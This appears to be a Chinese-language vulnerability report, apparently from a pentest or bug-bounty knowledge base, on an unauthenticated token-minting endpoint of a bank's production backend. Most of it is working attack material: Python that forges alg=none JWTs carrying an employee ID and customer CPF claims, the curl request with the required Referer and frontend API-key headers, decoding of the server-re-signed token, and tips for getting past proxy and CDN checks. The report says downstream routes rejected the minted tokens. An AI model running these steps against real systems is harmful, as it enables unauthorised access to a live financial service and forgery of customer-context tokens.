## 结论
Plataforma 360i 生产后端 `POST /v1/autorizacao/configuravel` 在无任何 Authorization/会话
（仅 Referer 白名单 + 前端硬编码 `x-itau-apikey`）下：
1. 解析调用方提供的 `base64(gzip(JWT))`；
2. 取其中 `ContextoCanal` 声明（员工工号/机构/客户 CPF/ISAM 组等，全部由调用方控制）；
3. 原样写入一个**由服务端密钥重新签名**的 HS256 JWT 并回吐。

服务端**完全不校验输入 JWT 的签名**：`alg=none`、错误密钥 HS256、直接篡改真实 ISAM token payload
（保留原签名）三种伪造方式均返回 200 并得到服务端签名的新 token。
即公网匿名者可无限次让生产后端为任意声明签发上下文令牌 → 未认证签名/上下文铸造 oracle。

实测下游 5 条路由对伪造 token 统一 403（Acesso Negado），**未取得权限翻转或客户数据**，故定为 medium。

## 前置
- 目标：`backendcanal360i-api.cloud.<ORG>`（AWS API Gateway + CloudFront，响应带 `x-amz-apigw-id`）。
- 头：
  - `Referer: https://<portal>.<ORG>/`（必须带尾斜杠，缺则 CloudFront 403/919）；
  - `x-itau-apikey: <FRONTEND_APIKEY>`（从 portal 主 bundle grep `x-itau-apikey` 现取，随发版轮换）；
  - `Content-Type: application/json`。
- 无需 Cookie / Authorization / Bearer。
- 本机挂代理/fake-ip 时 `curl --noproxy '*'`（python `trust_env=False`），否则代理页会伪造 200/500。

## 复现
```bash
# 1) 造 alg=none JWT，payload 放 ContextoCanal，再 base64(gzip(...))
python3 - <<'PY'
import json,base64,gzip
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=')
h=b64u(json.dumps({"alg":"none","typ":"JWT"}).encode())
ctx=json.dumps({"Canal.CodigoCanal":"40","Gerente.Funcional":"987335335",
                "Cliente.CPF.Completo":"<CPF>"})
p=b64u(json.dumps({"sub":"probe","exp":9999999999,"ContextoCanal":ctx}).encode())
jwt=h+b'.'+p+b'.'
open('uc.txt','w').write(base64.b64encode(gzip.compress(jwt)).decode())
PY
UC=$(cat uc.txt)

# 2) 呼叫铸造接口
curl -sk --noproxy '*' -D h.txt -o resp.json \
  -X POST 'https://backendcanal360i-api.cloud.<ORG>/v1/autorizacao/configuravel' \
  -H 'Referer: https://<portal>.<ORG>/' \
  -H 'Content-Type: application/json' \
  -H 'x-itau-apikey: <FRONTEND_APIKEY>' \
  -d "{\"requests\":[],\"conteudo\":{},\"user_context\":\"$UC\"}"
# 期望 200 / ~1052B / {"data":{"user_context":"H4sIAAAA..."}}

# 3) 解码回吐值，验证「服务端重签」
python3 - <<'PY'
import json,base64,gzip
d=json.load(open('resp.json'))
raw=gzip.decompress(base64.b64decode(d['data']['user_context'])).decode()
head,pay,_=raw.split('.')
def d64(s): return base64.urlsafe_b64decode(s+'='*(-len(s)%4)).decode()
print(d64(head))   # 期望 {"alg":"HS256","typ":"JWT"}
print(d64(pay))    # 期望 ContextoCanal 原样 + nbf/exp/iat/iss/aud
PY
```

## 判据
1. `POST` 无 Authorization → 200，body 有 `{"data":{"user_context":"<base64>"}}`；
2. 解码后 header 变成 `{"alg":"HS256","typ":"JWT"}`（服务端密钥，不是客户端硬编码），
   payload 里 `ContextoCanal` 与输入**逐字一致** → 服务端为调用方任意声明签名；
3. 三种伪造输入（`alg=none` / HS256 用错误密钥 / 篡改真实 token payload 保留原签名）均 200，
   输出上下文与输入一致 → 不验签；
4. 阴性对照：输入不含 `ContextoCanal` → 500 `System.NullReferenceException ... at CriarContexto:100`
   （证明差分确实来自该声明，不是统一伪造 200）。

## 下游有效性对照（必做，防止虚报）
```
Authorization: Bearer <铸造出的 token>
GET /v1/contexto_legado?manager_context_id=1&attendence_context_id=1&enum_structure_type=1
```
本例 → `403 / 157B {"message":"Acesso Negado","reason":"User is not authorized to access this resource"}`，
与 `Bearer a.b.c`、过期真实 ISAM token 的响应 md5 完全一致 ⇒ APIGW authorizer 统一拒绝，**未取得越权**。
若你的目标下游接受该 token，则风险等级要按实际能读到的数据重评。

## 常见失败原因
- Referer 缺失或少了尾斜杠 → 403/919（CloudFront 自定义拦截）。
- `x-itau-apikey` 取自旧 bundle 已轮换 → 401/403。
- 本机代理未加 `--noproxy '*'` → 代理页伪造 200/500。
- 直接把 `user_context` 传原始 JWT 字符串（未 base64+gzip）→ 解析失败。
- `requests[]` 数组只有第一条被处理（无批量能力）；`conteudo` 不参与输出上下文。

## 关联
同一主机同一路由 `/v1/autorizacao/configuravel` 另有「未捕获异常回显 .NET 完整堆栈」的信息泄露，
见 kb 1617 —— 那是不同漏洞（info-leak），本条是未认证签名 oracle（auth-bypass），两者可并存互补。